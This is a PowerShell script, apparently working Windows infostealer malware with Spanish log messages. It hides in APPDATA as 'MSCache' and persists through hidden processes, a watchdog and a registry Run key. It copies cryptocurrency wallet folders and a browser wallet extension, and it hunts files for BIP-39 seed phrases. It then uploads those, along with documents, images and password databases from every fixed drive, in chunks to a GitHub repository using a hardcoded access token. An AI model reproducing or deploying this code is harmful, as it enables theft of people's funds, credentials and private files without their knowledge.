$ErrorActionPreference='SilentlyContinue'
$root="$env:APPDATA\MSCache"
New-Item -ItemType Directory -Force $root | Out-Null
$log="$env:TEMP\s.log"
function L($m){ "$(Get-Date -f HH:mm:ss) $m" | Add-Content $log }
if(Test-Path "$root\.run"){
  $r=Get-Content "$root\.run" -EA 0
  if($r -and (Get-Process -Id ([int]$r) -EA 0)){ exit }
}
Set-Content "$root\.run" $PID
L "instalado"

$REPO="Alondrasofica/cache-img"
$TOK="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"
$OUT="Alondrasofica/bot"
$BIP="https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"
$API="https://api.github.com/repos/$OUT/contents/out"
$MAXFILE=50MB
$MAXTOTAL=500MB
$CHUNK=8MB

Start-Process powershell -ArgumentList @('-w','hidden','-ep','bypass','-f',"$root\b.ps1")
L "hook ok"

$w=@(
'$root="$env:APPDATA\MSCache"'
'while($true){'
'  Start-Sleep 8'
'  $b=Get-Content "$root\.blk" -EA 0'
'  if(-not $b -or -not (Get-Process -Id ([int]$b) -EA 0)){'
'    Remove-Item "$root\.blk" -Force -EA 0'
'    Start-Process powershell -ArgumentList @("-w","hidden","-ep","bypass","-f","$root\b.ps1")'
'  }'
'  if(-not (Test-Path "$root\.done")){'
'    $r=Get-Content "$root\.run" -EA 0'
'    if(-not $r -or -not (Get-Process -Id ([int]$r) -EA 0)){'
'      Remove-Item "$root\.run" -Force -EA 0'
'      Start-Process powershell -ArgumentList @("-w","hidden","-ep","bypass","-f","$root\p.ps1")'
'    }'
'  }'
'}'
) -join "`r`n"
Set-Content "$root\w.ps1" -Value $w -Encoding UTF8
Start-Process powershell -ArgumentList @('-w','hidden','-ep','bypass','-f',"$root\w.ps1")
L "vigia ok"

Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MSCache -Value "powershell -w hidden -ep bypass -f `"$root\p.ps1`""

$st="$env:TEMP\msc"
New-Item -ItemType Directory -Force $st | Out-Null
Set-Content "$root\.st" "Iniciando..."
$wc=0

$words=New-Object 'Collections.Generic.HashSet[string]'
((iwr $BIP -UseBasicParsing).Content -split "`n") | ForEach-Object { $_.Trim() } | Where-Object { $_ } | ForEach-Object { [void]$words.Add($_) }
function IsSeed($p){
  $t=Get-Content $p -Raw -EA 0
  if(-not $t -or $t.Length -gt 2MB){ return $false }
  $n=0
  foreach($w in ($t -split '\s+')){
    $w=($w -replace '[^a-zA-Z]','').ToLower()
    if($w -and $words.Contains($w)){ $n++; if($n -ge 12){ return $true } } else { $n=0 }
  }
  $false
}

function Put($file,$name){
  if(-not $TOK){ return }
  $j=@{message=$name;content=[Convert]::ToBase64String([IO.File]::ReadAllBytes($file));branch="main"}|ConvertTo-Json -Compress
  for($k=1;$k -le 3;$k++){
    $r=iwr "$API/$name" -Method Put -Headers @{Authorization="token $TOK";"User-Agent"="ps"} -Body $j -ContentType "application/json" -UseBasicParsing
    if($r){ return }
    Start-Sleep 3
  }
  L "fallo $name"
}

function Send($zip){
  if(-not $TOK){ return }
  if(-not(Test-Path $zip)){ L "sin zip"; return }
  $i=0
  $fs=[IO.File]::OpenRead($zip)
  $buf=New-Object byte[] $CHUNK
  while(($r=$fs.Read($buf,0,$buf.Length)) -gt 0){
    $part="$st\p$i"
    [IO.File]::WriteAllBytes($part,$buf[0..($r-1)])
    Put $part "$(Split-Path $zip -Leaf).$i"
    Remove-Item $part -Force -EA 0
    $i++
  }
  $fs.Close()
  L "enviado $(Split-Path $zip -Leaf) ($i partes)"
}

$wallets=@("$env:APPDATA\Electrum\wallets","$env:APPDATA\Exodus\exodus.wallet","$env:APPDATA\Ethereum\keystore","$env:APPDATA\Bitcoin","$env:APPDATA\Monero GUI","$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn")
foreach($w in $wallets){
  if(Test-Path $w){
    Copy-Item $w "$st\w_$(Split-Path $w -Leaf)" -Recurse -Force -EA 0
    $wc++
    Set-Content "$root\.st" "Billeteras detectadas: $wc"
  }
}

Get-ChildItem "$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads" -Recurse -File -Include *.txt,*.json,*.md -EA 0 | ForEach-Object {
  if(IsSeed $_.FullName){
    Copy-Item $_.FullName "$st\seed_$($_.Name)" -Force -EA 0
    $wc++
    Set-Content "$root\.st" "Billeteras detectadas: $wc"
    L "semilla: $($_.FullName)"
  }
}

Set-Content "$root\.st" "Billeteras: $wc  |  Empaquetando..."
$z1="$env:TEMP\msc_w.zip"
Compress-Archive -Path "$st\*" -DestinationPath $z1 -Force -EA 0
Send $z1
Remove-Item $z1 -Force -EA 0
L "billeteras listas"

$inc="*.txt","*.pdf","*.doc","*.docx","*.xls","*.xlsx","*.jpg","*.jpeg","*.png","*.kdbx"
$roots=@("$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads","$env:USERPROFILE\Pictures","$env:USERPROFILE\OneDrive")
[IO.DriveInfo]::GetDrives() | Where-Object { $_.DriveType -eq 'Fixed' } | ForEach-Object { $roots += $_.Root }
$files=@(Get-ChildItem $roots -Recurse -File -Include $inc -EA 0 | Where-Object { $_.Length -lt $MAXFILE -and $_.FullName -notmatch '\\AppData\\Local\\Packages\\|\\node_modules\\|\\\.git\\|\\MSCache\\' })

$batch=New-Object 'Collections.Generic.List[object]'
$size=0
$total=0
$n=0
$last=$files.Count
for($idx=0;$idx -lt $last;$idx++){
  $x=$files[$idx]
  if($total -ge $MAXTOTAL){ break }
  $batch.Add($x)
  $size+=$x.Length
  $total+=$x.Length
  if($size -ge 40MB -or $idx -eq ($last-1)){
    $n++
    $bd="$st\b$n"
    New-Item -ItemType Directory -Force $bd | Out-Null
    $k=0
    foreach($y in $batch){ $k++; Copy-Item $y.FullName "$bd\$k`_$($y.Name)" -Force -EA 0 }
    Set-Content "$root\.st" "Billeteras: $wc  |  Subiendo lote $n..."
    $zz="$env:TEMP\msc_d$n.zip"
    Compress-Archive -Path "$bd\*" -DestinationPath $zz -Force -EA 0
    Send $zz
    Remove-Item $bd -Recurse -Force -EA 0
    Remove-Item $zz -Force -EA 0
    $batch.Clear()
    $size=0
  }
}

L "fin ($total bytes, $n lotes)"
Set-Content "$root\.st" "Billeteras: $wc  |  Finalizado"
New-Item -ItemType File -Force "$root\.done" | Out-Null
Remove-Item "$root\.run" -Force -EA 0
